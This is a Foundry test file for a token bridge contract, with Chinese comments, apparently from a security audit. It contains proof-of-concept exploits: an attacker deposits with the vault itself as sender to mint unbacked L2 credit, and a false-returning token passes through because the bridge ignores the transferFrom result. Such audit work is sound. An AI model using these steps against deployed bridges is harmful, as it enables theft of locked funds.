// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

import { Vm } from "forge-std/Vm.sol";
import { IERC20 } from "@openzeppelin/contracts/interfaces/IERC20.sol";

import { L1BossBridge } from "../src/L1BossBridge.sol";
import { BridgeFixture } from "./base/BridgeFixture.t.sol";
import { FalseReturnToken } from "./base/Tokens.sol";

/// @title I1 — vault 余额 >= 所有未出金入金的累计额
/// @notice 双轨：`_holds` 是"应当成立"的正向断言（跑红 = 证伪成功）；
///         `_poc` 把违反态写成确定性复现（跑绿 = 复现成立）。
contract I1VaultSolvency is BridgeFixture {
    address internal l2Credit = makeAddr("l2Credit");

    // ---------------------------------------------------------------------
    // 正向断言：期望成立
    // ---------------------------------------------------------------------

    /// @dev 期望：vault 锁定量始终覆盖"已入金但尚未出金"的累计额。
    ///      当前实现无累计变量，只能靠 ghost 记账对照，因此本用例会被
    ///      "入金不增加 vault 余额"的路径打破。
    function test_I1_holds_vaultCoversUnwithdrawnDeposits() public {
        _depositAs(user, userInL2, 10e18);

        // 攻击者用 vault 自己作为 from，触发"自转账 + 铸币凭据"
        vm.prank(attacker);
        tokenBridge.depositTokensToL2(address(vault), l2Credit, 10e18);
        _recordDeposit(10e18);

        assertGe(
            token.balanceOf(address(vault)),
            ghostUnwithdrawn(),
            "I1: vault balance must cover all unwithdrawn deposits"
        );
    }

    // ---------------------------------------------------------------------
    // 证伪：两条确定性路径
    // ---------------------------------------------------------------------

    /// @dev 路径 A：`from = address(vault)`。bridge 对 vault 持有无限额度，
    ///      `transferFrom(vault, vault, amount)` 是一次空转自转账：
    ///      余额不变、不锁入任何资金，但 `Deposit` 事件照发。
    function test_I1_poc_depositFromVaultSelfTransfer() public {
        uint256 amount = 10e18;

        // 底仓：vault 必须先有余额，否则 OZ 的余额检查会挡住自转账
        _depositAs(user, userInL2, amount);
        uint256 vaultBalanceBefore = token.balanceOf(address(vault));
        assertEq(vaultBalanceBefore, amount);

        vm.recordLogs();
        vm.prank(attacker);
        tokenBridge.depositTokensToL2(address(vault), l2Credit, amount);
        Vm.Log[] memory depositLogs = _depositLogs(vm.getRecordedLogs());

        assertEq(token.balanceOf(address(vault)), vaultBalanceBefore, "vault balance unchanged by self transfer");
        assertEq(depositLogs.length, 1, "Deposit event emitted anyway");
        assertEq(depositLogs[0].emitter, address(tokenBridge));

        // 链下按事件铸币，但链上并未新增任何抵押
        _recordDeposit(amount);
        assertGt(ghostUnwithdrawn(), token.balanceOf(address(vault)), "invariant broken: credit > collateral");
        assertEq(ghostUnwithdrawn() - token.balanceOf(address(vault)), amount, "shortfall equals minted credit");
    }

    /// @dev 路径 B：返回 false 而不 revert 的 token。`L1BossBridge.sol:62`
    ///      丢弃 `transferFrom` 返回值，转账失败无法阻断入金流程。
    function test_I1_poc_falseReturnTokenCreditsL2WithoutFunds() public {
        uint256 amount = 100e18;
        FalseReturnToken weird = new FalseReturnToken();
        L1BossBridge weirdBridge = new L1BossBridge(IERC20(address(weird)));

        // 测试合约即 weirdBridge 的 owner
        weirdBridge.setSigner(operator.addr, true);
        weird.mint(user, amount);
        vm.prank(user);
        weird.approve(address(weirdBridge), amount);

        vm.recordLogs();
        vm.prank(user);
        weirdBridge.depositTokensToL2(user, l2Credit, amount);
        Vm.Log[] memory depositLogs = _depositLogs(vm.getRecordedLogs());

        assertEq(depositLogs.length, 1, "Deposit emitted although transferFrom returned false");
        assertEq(weird.balanceOf(address(weirdBridge.vault())), 0, "nothing was locked in vault");
        assertEq(weird.balanceOf(user), amount, "user balance untouched");
    }
}
